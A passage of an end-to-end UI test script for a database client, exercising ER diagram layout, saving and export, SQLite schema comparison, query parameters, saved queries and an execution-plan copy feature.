        await settings.getByRole("button", { name: "Remove tile server" }).click();
        await page.waitForFunction(() => document.querySelector('input[name="mapTiles"]')?.disabled === true && document.querySelector('input[name="tileUrl"]')?.value === "");
      });
      assert.deepEqual(await storedMap(), { tiles: false, tileName: "", tileUrl: "", tileAttribution: "", tileAttributionUrl: "" }, "Remove leaves no server");
      // Opened again with tiles off: a plain background, and nothing asked of any server.
      const before = tileRequests.length;
      await viewerToggle.click();
      await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 34 + 12);
      await viewer.getByText(/^Plain background: no map tiles are loaded\./).waitFor();
      await twoFrames();
      assert.equal(await mapHost.locator(".map-tiles").count(), 0);
      assert.equal(tileRequests.length, before, "with tiles off the core asks nothing");
    } finally {
      // A dialog left open by a failure above is closed first, so the cleanup cannot hide it.
      if (await page.locator(".settings-dialog").count()) await page.locator(".settings-dialog .wizard-header button").click();
      // The steps above end with the server removed; one that failed earlier may have left it.
      await withSettings("map", async (settings) => {
        const remove = settings.getByRole("button", { name: "Remove tile server" });
        if (await remove.count()) await remove.click();
        await page.waitForFunction(() => document.querySelector('input[name="mapTiles"]')?.disabled === true);
      });
      tileServer.close();
    }
    await viewerToggle.click();
    await viewer.waitFor({ state: "detached" });
  }

  // Where the saved ER diagram's table, note and group were drawn when it was saved (SDB-219),
  // checked again after the restart below.
  let savedDiagramMarks = null;
  // Needs (e2e/steps.mjs): from orders in Shop's Tables folder, which the windows step left expanded.
  step("ER diagram: read from the explorer's catalog, laid out once by the core, panned and zoomed, exported", { needs: ["foreign keys: open the re", "windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)"] });
  {
    // Run alone (e2e/steps.mjs), a table data tab can be in front: the diagram's SQL below needs a
    // query tab, as the full run has here.
    if ((await panel.locator(".cm-content").count()) === 0) await newQuery("Shop (SQLite)", "");
    const queryTitle = (await page.locator(".tabbar .tab.active").innerText()).trim();
    const queryTab = page.locator(".tabbar .tab").filter({ hasText: new RegExp(`^${queryTitle}$`) });
    // Around one table: orders and the customer it points to, in crow's foot notation.
    await page.getByRole("button", { name: "Expand or collapse orders", exact: true }).click({ button: "right" });
    await page.getByRole("menuitem", { name: "ER diagram of related tables" }).click();
    await page.locator(".tabbar .tab.active", { hasText: "orders · ER diagram" }).waitFor();
    const view = page.locator(".tab-panel:not([hidden]) .er-view");
    const canvas = view.locator(".er-canvas");
    await canvas.locator(".er-node").nth(1).waitFor();
    assert.equal(await canvas.locator(".er-node").count(), 2);
    assert.equal(await canvas.locator(".er-edge").count(), 1);
    await view.locator(".er-status", { hasText: "2 tables, 1 relation" }).waitFor();
    assert.equal(await canvas.locator(".er-node.focus .er-title").textContent(), "orders");
    assert.deepEqual(await canvas.locator(".er-node.focus .er-name").allTextContents(), ["id", "customer_id", "created", "total"]);
    assert.deepEqual(await canvas.locator(".er-node.focus .er-key").allTextContents(), ["PK", "FK"]);
    assert.equal(await canvas.getAttribute("data-layouts"), "1");
    // One plain object panel (ADR-100, point 2): the object bar with the diagram and its tools,
    // the options row, the status row, then the canvas.
    await assertPlainObjectPanel(view, { connection: "Shop", last: "er-canvas" });
    await view.locator('.object-bar .object-name[title="orders · ER diagram"]').waitFor();
    await view.getByRole("toolbar", { name: "Diagram", exact: true }).getByRole("button", { name: "Export", exact: true }).waitFor();
    await view.getByRole("toolbar", { name: "Diagram options", exact: true }).getByRole("button", { name: "Zoom in" }).waitFor();
    await shot("sdb-23-focus");
    await setTheme("dark", "dark");
    await shot("sdb-23-focus-dark");
    await setTheme("light", "light");
    // Keys only and names only lay it out again; the catalog is not read again.
    await view.getByRole("radio", { name: "Keys only" }).click();
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .er-canvas")?.getAttribute("data-layouts") === "2");
    assert.deepEqual(await canvas.locator(".er-node.focus .er-name").allTextContents(), ["id", "customer_id"]);
    await view.getByRole("radio", { name: "Names only" }).click();
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .er-canvas")?.getAttribute("data-layouts") === "3");
    assert.equal(await canvas.locator(".er-name").count(), 0);
    // The columns choice is the shared segmented control (SDB-605): a track with the chosen
    // option raised, and Home moves the choice (and the focus) back to the first option.
    const diagramColumns = view.getByRole("radiogroup", { name: "Columns shown" });
    assert.equal(await diagramColumns.getAttribute("class"), "segment-control");
    await diagramColumns.getByRole("radio", { name: "Names only" }).focus();
    await page.keyboard.press("Home");
    const allColumns = diagramColumns.getByRole("radio", { name: "All columns" });
    assert.equal(await allColumns.getAttribute("aria-checked"), "true");
    assert.equal(await allColumns.evaluate((radio) => radio === document.activeElement), true);
    await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .er-canvas")?.getAttribute("data-layouts") === "4");
    // A table's menu opened at the window's bottom-right corner stays inside the window, every
    // item where a click reaches it (SDB-255). The menu opens where the event says the pointer
    // is, so the event is sent on the table with the corner's coordinates.
    await canvas.locator(".er-node:not(.focus) .er-box").evaluate((box) => {
      box.dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, button: 2, clientX: window.innerWidth - 4, clientY: window.innerHeight - 4 }));
    });
    const edgeMenu = view.getByRole("menu").filter({ has: page.getByRole("menuitem", { name: "Focus on this table" }) });
    await edgeMenu.waitFor();
    await page.waitForFunction(() => {
      const menu = [...document.querySelectorAll(".tab-panel:not([hidden]) .object-menu")].find((m) => m.textContent.includes("Focus on this table"));
      if (!menu) return false;
      const box = menu.getBoundingClientRect();
      const inside = box.left >= 0 && box.top >= 0 && box.right <= window.innerWidth && box.bottom <= window.innerHeight;
      const reachable = [...menu.querySelectorAll('[role="menuitem"]')].every((item) => {
        const r = item.getBoundingClientRect();
        return menu.contains(document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2));
      });
      return inside && reachable;
    });
    await lookOf("dark");
    await shot("sdb-255-er-menu-edge-dark");
    await lookOf("light");
    await shot("sdb-255-er-menu-edge-light");
    await page.keyboard.press("Escape");
    await edgeMenu.waitFor({ state: "detached" });
    // A table's menu focuses on it in a new tab.
    await canvas.locator(".er-node:not(.focus) .er-box").click({ button: "right" });
    await page.getByRole("menuitem", { name: "Focus on this table" }).click();
    await page.locator(".tabbar .tab.active", { hasText: "customer · ER diagram" }).waitFor();
    await page.locator(".tab-panel:not([hidden]) .er-node.focus .er-title", { hasText: "customer" }).waitFor();
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab.active", { hasText: "orders · ER diagram" }).waitFor();
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab", { hasText: "orders · ER diagram" }).waitFor({ state: "detached" });

    // SDB-219 (ADR-084): a diagram saved with a table moved, a note and a colored group opens
    // again the same from the palette, and its four exports still work. The restart step
    // opens it once more and deletes it.
    {
      await page.getByRole("button", { name: "Expand or collapse orders", exact: true }).click({ button: "right" });
      await page.getByRole("menuitem", { name: "ER diagram of related tables" }).click();
      await page.locator(".tabbar .tab.active", { hasText: "orders · ER diagram" }).waitFor();
      await canvas.locator(".er-node").nth(1).waitFor();
      const layoutCount = async () => Number(await canvas.getAttribute("data-layouts"));
      const before = await layoutCount();
      const customer = canvas.locator(".er-node:not(.focus)");
      const startTransform = await customer.getAttribute("transform");
      const from = await customer.locator(".er-box").boundingBox();
      await page.mouse.move(from.x + 24, from.y + 8);
      await page.mouse.down();
      await page.mouse.move(from.x + 24 - 140, from.y + 8 + 200, { steps: 6 });
      await page.mouse.up();
      await page.waitForFunction((n) => Number(document.querySelector(".tab-panel:not([hidden]) .er-canvas")?.getAttribute("data-layouts")) > n, before);
      assert.notEqual(await customer.getAttribute("transform"), startTransform, "the table moved");
      await view.locator(".er-status", { hasText: "Unsaved changes" }).waitFor();
      await page.locator(".tabbar .tab.active .tab-unsaved").waitFor();
      // A note, in amber.
      await view.getByRole("button", { name: "Add note", exact: true }).click();
      const noteDialog = page.getByRole("dialog", { name: "Note" });
      await noteDialog.locator("textarea").fill("Orders are never deleted.\nAsk billing first.");
      await noteDialog.getByRole("radio", { name: "Amber" }).click();
      await noteDialog.getByRole("button", { name: "Done" }).click();
      const note = canvas.locator(".er-note.er-color-amber", { hasText: "Orders are never deleted." });
      await note.waitFor();
      // It lands in empty space next to the focused table, never on it.
      const noteBox = await note.locator("rect").boundingBox();
      const ordersBox = await canvas.locator(".er-node.focus .er-box").boundingBox();
      assert.ok(
        noteBox.x >= ordersBox.x + ordersBox.width || noteBox.x + noteBox.width <= ordersBox.x
          || noteBox.y >= ordersBox.y + ordersBox.height || noteBox.y + noteBox.height <= ordersBox.y,
        `the new note does not cover the table: ${JSON.stringify({ noteBox, ordersBox })}`,
      );
      // A blue group around orders, from its menu: the table's header, since its rows (each with
      // its own tooltip) cover the middle of its box.
      await canvas.locator(".er-node.focus .er-title").click({ button: "right" });
      await page.getByRole("menuitem", { name: "Group…" }).click();
      const groupDialog = page.getByRole("dialog", { name: "Group of tables" });
      await groupDialog.getByRole("textbox").fill("Sales");
      await groupDialog.getByRole("radio", { name: "Blue" }).click();
      await groupDialog.getByRole("button", { name: "Done" }).click();
      await canvas.locator(".er-group-frame.er-color-blue", { hasText: "Sales" }).waitFor();
      // Saved under a name: the tab takes it and the unsaved mark goes.
      await view.getByRole("button", { name: "Save", exact: true }).click();
      const saveDialog = page.getByRole("dialog", { name: "Save the diagram" });
      await saveDialog.getByRole("textbox").fill("Orders diagram");
      await saveDialog.getByRole("button", { name: "Save", exact: true }).click();
      await view.locator(".er-status", { hasText: "Saved as Orders diagram" }).waitFor();
      await page.locator(".tabbar .tab.active", { hasText: "Orders diagram" }).waitFor();
      assert.equal(await page.locator(".tabbar .tab.active .tab-unsaved").count(), 0);
      const marks = async () => ({
        customer: await customer.getAttribute("transform"),
        note: await canvas.locator(".er-note").getAttribute("transform"),
        group: await canvas.locator(".er-group-frame").getAttribute("transform"),
      });
      savedDiagramMarks = await marks();
      await shot("sdb-219-saved");
      await setTheme("dark", "dark");
      await shot("sdb-219-saved-dark");
      await setTheme("light", "light");
      // Closed (it asks nothing: it is saved) and opened again from the palette.
      await page.keyboard.press("Control+w");
      await page.locator(".tabbar .tab", { hasText: "Orders diagram" }).waitFor({ state: "detached" });
      await page.keyboard.press("Control+Shift+P");
      const savedPalette = page.getByRole("dialog", { name: "Command palette" });
      await savedPalette.getByRole("combobox").fill("Orders diagram");
      await savedPalette.locator(".palette-item", { hasText: "Saved ER diagram" }).first().click();
      await page.locator(".tabbar .tab.active", { hasText: "Orders diagram" }).waitFor();
      await canvas.locator(".er-note", { hasText: "Orders are never deleted." }).waitFor();
      await canvas.locator(".er-group-frame", { hasText: "Sales" }).waitFor();
      assert.deepEqual(await marks(), savedDiagramMarks, "the saved diagram opens again the same");
      assert.equal(await canvas.locator(".er-node.new, .er-gone").count(), 0, "no table is new or gone");
      assert.equal(await page.locator(".tabbar .tab.active .tab-unsaved").count(), 0);
      await shot("sdb-219-reopened");
      // Its exports: the images carry the note and the group; the texts are the model's.
      const exports = {};
      for (const [extension, item] of Object.entries({ png: "PNG image…", svg: "SVG image…", mmd: "Mermaid…", dbml: "DBML…" })) {
        const target = join(tmpdir(), `spelaion-sdb219-${process.pid}.${extension}`);
        await page.evaluate((path) => (window.__spelaionSavePath = path), target);
        await view.getByRole("button", { name: "Export", exact: true }).click();
        await page.getByRole("menuitem", { name: item }).click();
        await view.getByText(`Saved spelaion-sdb219-${process.pid}.${extension}`).waitFor({ timeout: 60_000 });
        exports[extension] = target;
      }
      await page.evaluate(() => delete window.__spelaionSavePath);
      assert.deepEqual([...readFileSync(exports.png).subarray(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
      const savedSvg = readFileSync(exports.svg, "utf8");
      assert.ok(savedSvg.includes("Sales") && savedSvg.includes("Orders are never deleted.") && !savedSvg.includes("var(--"), "the SVG carries the note, the group and real colors");
      assert.ok(!savedSvg.includes(">New<"), "the marks of the screen stay out of the file");
      const { default: savedMermaid } = await import("mermaid");
      await savedMermaid.parse(readFileSync(exports.mmd, "utf8"));
      const { Parser: SavedParser } = await import("@dbml/core");
      assert.equal(new SavedParser().parse(readFileSync(exports.dbml, "utf8"), "dbml").schemas.flatMap((schema) => schema.tables).length, 2);
      for (const path of Object.values(exports)) rmSync(path, { force: true });
      await page.keyboard.press("Control+w");
      await page.locator(".tabbar .tab", { hasText: "Orders diagram" }).waitFor({ state: "detached" });
    }

    // The schema's explorer menu: the demo's three tables, product with no keys.
    const mainRow = page.getByRole("button", { name: "Expand or collapse schema main" });
    await mainRow.scrollIntoViewIfNeeded();
    await mainRow.click({ button: "right" });
    await page.getByRole("menuitem", { name: "ER diagram", exact: true }).click();
    await page.locator(".tabbar .tab.active", { hasText: "main · ER diagram" }).waitFor();
    await page.locator(".tab-panel:not([hidden]) .er-status", { hasText: "3 tables, 1 relation" }).waitFor();
    // The status line can show before the tables are drawn: wait for the third one, then count.
    await page.locator(".tab-panel:not([hidden]) .er-node").nth(2).waitFor();
    assert.equal(await page.locator(".tab-panel:not([hidden]) .er-node").count(), 3);
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab", { hasText: "main · ER diagram" }).waitFor({ state: "detached" });
    await queryTab.click();

    // 200 generated tables in the schema (dropped below): chains, hubs and lone tables.
    const big = [];
    for (let i = 0; i < 200; i++) {
      const columns = ["id integer primary key", "name text"];
      if (i > 0 && i % 23 !== 0) columns.push(`parent_id integer references er_t${String(Math.floor(i * 0.618)).padStart(3, "0")}`);
      if (i > 3 && i % 3 === 0) columns.push(`hub_id integer not null references er_t${String(i % 4).padStart(3, "0")}`);
      big.push(`create table er_t${String(i).padStart(3, "0")} (${columns.join(", ")});`);
    }
    await replaceQuery(panel, big.join("\n"));
    await run(panel);
    await panel.locator(".statusline", { hasText: "200 OK, 0 failed, 0 not run" }).waitFor({ timeout: 60_000 });
    try {
      // The palette's command: the diagram of the active console's schema.
      await page.keyboard.press("Control+Shift+P");
      const erPalette = page.getByRole("dialog", { name: "Command palette" });
      await erPalette.getByRole("combobox").fill("ER diagram of the current");
      await page.keyboard.press("Enter");
      await page.locator(".tabbar .tab.active", { hasText: "main · ER diagram" }).waitFor();
      const schemaView = page.locator(".tab-panel:not([hidden]) .er-view");
      const schemaCanvas = schemaView.locator(".er-canvas");
      await schemaView.locator(".er-status", { hasText: "203 tables" }).waitFor({ timeout: 60_000 });
      await schemaCanvas.locator(".er-node").nth(202).waitFor();
      assert.equal(await schemaCanvas.getAttribute("data-layouts"), "1");
      const layoutsNow = () => schemaCanvas.getAttribute("data-layouts");
      // Pan (drag, arrows) and zoom (wheel, keys, buttons, fit) never lay it out again.
      const zoomBefore = await schemaView.locator(".er-zoom").innerText();
      const box = await schemaCanvas.boundingBox();
      await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
      await page.mouse.wheel(0, -600);
      await page.waitForFunction((before) => document.querySelector(".tab-panel:not([hidden]) .er-zoom")?.textContent !== before, zoomBefore);
      // Dragging a table moves it (ADR-084): the pan starts on the background between them.
      const empty = await page.evaluate(({ x, y, width, height }) => {
        for (let dy = 8; dy < height - 8; dy += 6) {
          for (let dx = 8; dx < width - 8; dx += 6) {
            const element = document.elementFromPoint(x + dx, y + dy);
            if (element?.closest(".er-canvas") && !element.closest("[data-node],[data-gone],[data-note],[data-group]")) return { x: x + dx, y: y + dy };
          }
        }
        return null;
      }, box);
      assert.ok(empty, "the diagram has background to drag");
      await page.mouse.move(empty.x, empty.y);
      await page.mouse.down();
      await page.mouse.move(empty.x + 120, empty.y + 80, { steps: 5 });
      await page.mouse.up();
      await schemaCanvas.focus();
      for (const key of ["ArrowLeft", "ArrowDown", "+", "-", "1", "0"]) await page.keyboard.press(key);
      await schemaView.getByRole("button", { name: "Zoom in" }).click();
      await schemaView.getByRole("button", { name: "Fit to screen" }).click();
      assert.equal(await layoutsNow(), "1", "panning and zooming never ask for a new layout");
      await shot("sdb-23-schema-200");
      await setTheme("dark", "dark");
      await shot("sdb-23-schema-200-dark");
      await setTheme("light", "light");
      // The layout of 203 tables, from the click to the boxes on screen.
      const started = Date.now();
      await schemaView.getByRole("radio", { name: "Keys only" }).click();
      await page.waitForFunction(() => document.querySelector(".tab-panel:not([hidden]) .er-canvas")?.getAttribute("data-layouts") === "2");
      console.log(`  ER diagram of 203 tables: a new layout on screen in ${Date.now() - started} ms`);
      await shot("sdb-23-schema-200-keys");
      // A click on a table lights up its relations.
      await schemaCanvas.locator(".er-node", { hasText: "er_t001" }).locator(".er-box").click({ force: true });
      await schemaCanvas.locator(".er-node.selected .er-title", { hasText: "er_t001" }).waitFor();
      assert.ok((await schemaCanvas.locator(".er-edge.lit").count()) > 0);
      await page.keyboard.press("Escape");

      // Exports: PNG and SVG drawn here and checked by the core; Mermaid and DBML written by the
      // core, and parsed here by their own tools.
      const files = { png: "PNG image…", svg: "SVG image…", mmd: "Mermaid…", dbml: "DBML…" };
      const saved = {};
      for (const [extension, item] of Object.entries(files)) {
        const target = join(tmpdir(), `spelaion-er-${process.pid}.${extension}`);
        await page.evaluate((path) => (window.__spelaionSavePath = path), target);
        await schemaView.getByRole("button", { name: "Export", exact: true }).click();
        await page.getByRole("menuitem", { name: item }).click();
        await schemaView.getByText(`Saved spelaion-er-${process.pid}.${extension}`).waitFor({ timeout: 60_000 });
        saved[extension] = target;
      }
      await page.evaluate(() => delete window.__spelaionSavePath);
      assert.deepEqual([...readFileSync(saved.png).subarray(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
      const svgText = readFileSync(saved.svg, "utf8");
      assert.match(svgText, /^<svg[^>]*xmlns="http:\/\/www.w3.org\/2000\/svg"/);
      assert.ok(svgText.includes("er_t199") && !svgText.includes("var(--"), "the SVG carries every table and real colors");
      const mermaidText = readFileSync(saved.mmd, "utf8");
      const dbmlText = readFileSync(saved.dbml, "utf8");
      const { default: mermaid } = await import("mermaid");
      await mermaid.parse(mermaidText);
      const { Parser } = await import("@dbml/core");
      const database = new Parser().parse(dbmlText, "dbml");
      assert.equal(database.schemas.flatMap((schema) => schema.tables).length, 203);
      assert.ok(mermaidText.includes('"customer" ||..o{ "orders" : "fk_0"'), mermaidText.slice(0, 400));
      for (const path of Object.values(saved)) rmSync(path, { force: true });

      // The same command again shows the tab already open on that schema.
      await queryTab.click();
      await page.keyboard.press("Control+Shift+P");
      await erPalette.getByRole("combobox").fill("ER diagram of the current");
      await page.keyboard.press("Enter");
      await page.locator(".tabbar .tab.active", { hasText: "main · ER diagram" }).waitFor();
      assert.equal(await page.locator(".tabbar .tab", { hasText: "main · ER diagram" }).count(), 1);
      await page.keyboard.press("Control+w");
      await page.locator(".tabbar .tab", { hasText: "main · ER diagram" }).waitFor({ state: "detached" });
    } finally {
      // Back to the demo's three tables.
      const drops = [];
      // From er_t200, which was never created: one statement more than the create script, so
      // this run's summary is not its "200 OK", which the status line still shows until this
      // run starts. The next step's Run must come after this run has ended, or the editor
      // ignores it while this one is running. (Only drops, as before: a result here changes what
      // the next step finds in the panel.)
      for (let i = 200; i >= 0; i--) drops.push(`drop table if exists er_t${String(i).padStart(3, "0")};`);
      await queryTab.click();
      await replaceQuery(panel, drops.join("\n"));
      await run(panel);
      const risk = page.getByRole("dialog", { name: "Run these statements?" });
      await risk.getByRole("button", { name: "Run anyway", exact: true }).click({ timeout: 30_000 });
      await panel.locator(".statusline", { hasText: "201 OK, 0 failed, 0 not run" }).waitFor({ timeout: 60_000 });
    }
  }

  // Needs (e2e/steps.mjs): from Shop's schema main, which the explorer step expanded.
  step("schema compare: from a schema's menu, the core compares two schemas and nothing opens in the editor until asked", { needs: ["explorer: view rows and generate SQL written by the core"] });
  {
    // SQLite's main with itself: the dialog, the core's reads and its report, without a script
    // to open. The round trips of every engine are the core's tests (ADR-070).
    await page.getByRole("button", { name: "Expand or collapse schema main", exact: true }).first().click({ button: "right" });
    await page.getByRole("menuitem", { name: "Compare schemas…" }).click();
    const compare = page.getByRole("dialog", { name: "Compare schemas" });
    await compare.locator('select[name="targetSchema"]').selectOption("main");
    await compare.getByRole("button", { name: "Compare", exact: true }).click();
    await compare.getByRole("status").filter({ hasText: /^The schemas are the same \(\d+ objects? compared\)\.$/ }).waitFor();
    assert.equal(await compare.getByRole("button", { name: "Open script", exact: true }).count(), 0);
    await shot("sdb-34-compare-same");
    await compare.getByRole("button", { name: "Cancel", exact: true }).click();
    await compare.waitFor({ state: "detached" });
  }

  step("schema compare: two SQLite files that differ, the report of each object, and a script that opens on the target without running");
  {
    // Two files written here, each pasted as a personal connection: a table only in each, a
    // table whose column's type differs, and a view whose text differs. No server is needed.
    const { DatabaseSync } = await import("node:sqlite");
    const files = { "Compare A": join(userDir, "compare-a.sqlite"), "Compare B": join(userDir, "compare-b.sqlite") };
    const write = (file, sql) => {
      const db = new DatabaseSync(file);
      db.exec(sql);
      db.close();
    };
    write(files["Compare A"], [
      "CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT NOT NULL, price REAL);",
      "CREATE TABLE only_s (id INTEGER PRIMARY KEY);",
      "CREATE VIEW v_items AS SELECT id, name FROM items;",
    ].join("\n"));
    write(files["Compare B"], [
      "CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT NOT NULL, price INTEGER);",
      "CREATE TABLE only_t (id INTEGER PRIMARY KEY);",
      "CREATE VIEW v_items AS SELECT id FROM items;",
      "INSERT INTO items VALUES (1, 'kept', 2);",
    ].join("\n"));
    for (const [name, file] of Object.entries(files)) {
      const text = `schema_version = 1\nname = "${name}"\nengine = "sqlite"\ndatabase = '${file.replaceAll("\\", "/")}'\n`;
      await page.evaluate((value) => (navigator.clipboard.readText = () => Promise.resolve(value)), text);
      await page.locator(".connection-row").first().click({ button: "right" });
      await page.getByRole("menuitem", { name: "Paste connection" }).click();
      const pasted = page.locator(".modal.wizard");
      await pasted.getByRole("heading", { name: `Edit ${name}` }).waitFor();
      await pasted.getByRole("button", { name: "Cancel", exact: true }).click();
      await pasted.waitFor({ state: "detached" });
    }
    // Both connected in the explorer: B opened and folded again, then A, whose schema is the source.
    const twisty = (name) => page.getByRole("button", { name: `Expand or collapse ${name}`, exact: true });
    await twisty("Compare B").click();
    // A schema's row is a div with the button role, so the path asks for the role, not the tag.
    const schemaAfter = (name) =>
      page.locator(`.connection-row:has-text("${name}")`).locator('xpath=following::*[@role="button"][@aria-label="Expand or collapse schema main"][1]');
    await schemaAfter("Compare B").waitFor();
    await twisty("Compare B").click();
    await twisty("Compare A").click();
    await schemaAfter("Compare A").click({ button: "right" });
    await page.getByRole("menuitem", { name: "Compare schemas…" }).click();
    const compare = page.getByRole("dialog", { name: "Compare schemas" });
    await compare.getByText("Source: Compare A · main").waitFor();
    await compare.locator('select[name="targetConnection"]').selectOption({ label: "Compare B" });
    await compare.locator('select[name="targetSchema"] option[value="main"]').waitFor({ state: "attached" });
    await compare.locator('select[name="targetSchema"]').selectOption("main");
    await compare.getByRole("button", { name: "Compare", exact: true }).click();
    await compare.getByRole("status").filter({ hasText: "4 objects differ; 0 are the same." }).waitFor();
    const objects = compare.getByRole("listbox", { name: "Objects that differ" });
    assert.deepEqual(
      (await objects.getByRole("option").allInnerTexts()).map((text) => text.replace(/\s+/g, " ").trim()),
      [
        "items Table · Changed",
        "only_s Table · Only in the source",
        "only_t Table · Only in the target",
        "v_items View · Changed",
      ],
    );
    // The changed table: its column's type side by side.
    await objects.getByRole("option", { name: /^items/ }).click();
    const properties = compare.locator(".schema-compare-properties");
    await properties.locator("tr", { hasText: "Column price" }).filter({ hasText: "Type" }).filter({ hasText: "REAL" }).filter({ hasText: "INTEGER" }).waitFor();
    await shot("sdb-34-compare-report");
    await darkShot("sdb-34-compare-report-dark");
    // The changed view: its text, line by line.
    await objects.getByRole("option", { name: /^v_items/ }).click();
    const diff = compare.locator(".schema-compare-diff");
    await diff.locator(".diff-added", { hasText: "SELECT id, name FROM items" }).waitFor();
    await diff.locator(".diff-removed", { hasText: "SELECT id FROM items" }).waitFor();
    // The script opens in a new tab on the target's connection; nothing has run.
    const tabsBefore = await page.locator(".tabbar .tab").count();
    await compare.getByRole("button", { name: "Open script", exact: true }).click();
    await compare.waitFor({ state: "detached" });
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, tabsBefore);
    const scriptPanel = page.locator(".tab-panel:not([hidden])");
    // The tab's connection is its editor's connection select; the status only says it connected.
    await scriptPanel.locator(".status-connected").waitFor();
    assert.equal(
      await scriptPanel.getByRole("combobox", { name: "Connection", exact: true }).evaluate((el) => el.selectedOptions[0].text),
      "Compare B (sqlite)",
    );
    const script = await scriptPanel.locator(".cm-content").innerText();
    assert.match(script, /^-- Makes schema main like schema main/);
    assert.match(script, /CREATE TABLE .*only_s/);
    assert.match(script, /Only in the target, left in place:/);
    const target = new DatabaseSync(files["Compare B"], { readOnly: true });
    assert.equal(target.prepare("SELECT count(*) AS n FROM sqlite_master WHERE name = 'only_s'").get().n, 0, "nothing ran on the target");
    assert.equal(target.prepare("SELECT count(*) AS n FROM items").get().n, 1);
    target.close();
    await page.keyboard.press("Control+w");
    // The two connections go, as they came.
    await twisty("Compare A").click();
    for (const name of Object.keys(files)) {
      await (await connectionMenu(name)).getByRole("menuitem", { name: "Delete…" }).click();
      const confirmDelete = page.getByRole("dialog", { name: "Delete connection?" });
      await confirmDelete.getByRole("button", { name: "Delete connection", exact: true }).click();
      await confirmDelete.waitFor({ state: "detached" });
    }
    await page.locator(".connection-row", { hasText: "Compare A" }).waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): on a Shop query tab, which this step only needs open.
  step("query parameters: :name values asked once, written in by the core", { needs: ["foreign keys: open the re", "SQLite: aggregation"] });
  await replaceQuery(panel, "select :name as who, :n + 1 as next, :name || '!' as again;");
  await run(panel);
  const paramsDialog = page.getByRole("dialog", { name: "Query parameters" });
  await paramsDialog.locator(".field .mono").nth(1).waitFor();
  assert.deepEqual(await paramsDialog.locator(".field .mono").allInnerTexts(), [":name", ":n"]);
  await page.keyboard.insertText("O'Brien");
  await paramsDialog.locator("input").nth(1).fill("41");
  await shot("05g-query-parameters");
  await page.keyboard.press("Enter");
  await paramsDialog.waitFor({ state: "detached" });
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  {
    const box = await panel.locator(".grid-scroller").boundingBox();
    const before = await page.evaluate(() => window.__copied.length);
    await page.mouse.click(box.x + 80, box.y + 34 + 12);
    await page.keyboard.press("Control+a");
    await page.keyboard.press("Control+c");
    assert.equal((await copied(before + 1)).trimEnd(), "O'Brien\t42\tO'Brien!");
  }
  // The values are offered again; Escape cancels without running.
  await run(panel);
  assert.equal(await page.getByRole("dialog", { name: "Query parameters" }).locator("input").first().inputValue(), "O'Brien");
  await page.keyboard.press("Escape");
  await page.getByRole("dialog", { name: "Query parameters" }).waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): on a Shop query tab, which this step only needs open.
  step("saved queries: Ctrl+S names the SQL, the panel opens and deletes it", { needs: ["foreign keys: open the re", "SQLite: aggregation"] });
  await replaceQuery(panel, "select 'snippet_marker' as saved;");
  await page.keyboard.press("Control+s");
  const saveDialog = page.getByRole("dialog", { name: "Save query" });
  await saveDialog.getByLabel("Name").fill("Marker query");
  await page.keyboard.press("Enter");
  await panel.getByRole("status").filter({ hasText: "Saved as “Marker query”" }).waitFor();
  // Saving again offers the same name and replaces the saved SQL.
  await replaceQuery(panel, "select 'snippet_marker' as saved, 2 as version;");
  await panel.getByRole("button", { name: "Save", exact: true }).click();
  assert.equal(await page.getByRole("dialog", { name: "Save query" }).getByLabel("Name").inputValue(), "Marker query");
  await page.keyboard.press("Enter");
  await page.getByRole("button", { name: "Saved queries", exact: true }).click();
  const snippets = page.getByRole("complementary", { name: "Saved queries" });
  const markerEntry = snippets.locator(".snippet-entry", { hasText: "Marker query" });
  await markerEntry.locator(".history-sql", { hasText: "2 as version" }).waitFor();
  assert.equal(await snippets.locator(".snippet-entry").count(), 1);
  await shot("05h-saved-queries");
  await markerEntry.getByRole("button", { name: "Open" }).click();
  await snippets.waitFor({ state: "detached" });
  assert.equal(await panel.locator(".cm-content").innerText(), "select 'snippet_marker' as saved, 2 as version;");
  await page.getByRole("button", { name: "Saved queries", exact: true }).click();
  await markerEntry.getByText("Organize", { exact: true }).click();
  await markerEntry.getByRole("button", { name: "Delete", exact: true }).click();
  // The shared delete confirmation (SDB-89): it names the target, Cancel has the focus, Escape
  // cancels, and the danger button says what it does.
  const deleteSaved = page.getByRole("dialog", { name: "Delete saved query?" });
  await deleteSaved.getByText("Marker query will be removed from this computer.", { exact: false }).waitFor();
  assert.equal(await deleteSaved.getByRole("button", { name: "Cancel" }).evaluate((button) => button === document.activeElement), true);
  await page.keyboard.press("Escape");
  await deleteSaved.waitFor({ state: "detached" });
  await markerEntry.getByRole("button", { name: "Delete", exact: true }).click();
  await deleteSaved.getByRole("button", { name: "Delete saved query", exact: true }).click();
  await snippets.getByText("No saved queries yet.", { exact: false }).waitFor();
  await page.getByRole("button", { name: "Close saved queries" }).click();

  // Needs (e2e/steps.mjs): on a Shop query tab, which this step only needs open.
  step("SQLite plan: Copy for an assistant shows the text without its literals, from the button and the palette, and copies it", { needs: ["foreign keys: open the re", "SQLite: aggregation"] });
  {
    await replaceQuery(panel, "select c.country, o.total from orders o join customer c on c.id = o.customer_id where c.country = 'smoke_secret_value' and o.total > 4242.5;");
    await panel.getByRole("button", { name: "Explain query", exact: true }).click();
    const planView = panel.getByRole("region", { name: "Execution plan", exact: true });
    await planView.getByText("Estimates only", { exact: false }).waitFor();
    await planView.getByRole("button", { name: "Copy for an assistant…", exact: true }).click();
    const assistant = page.getByRole("dialog", { name: "Copy for an assistant" });
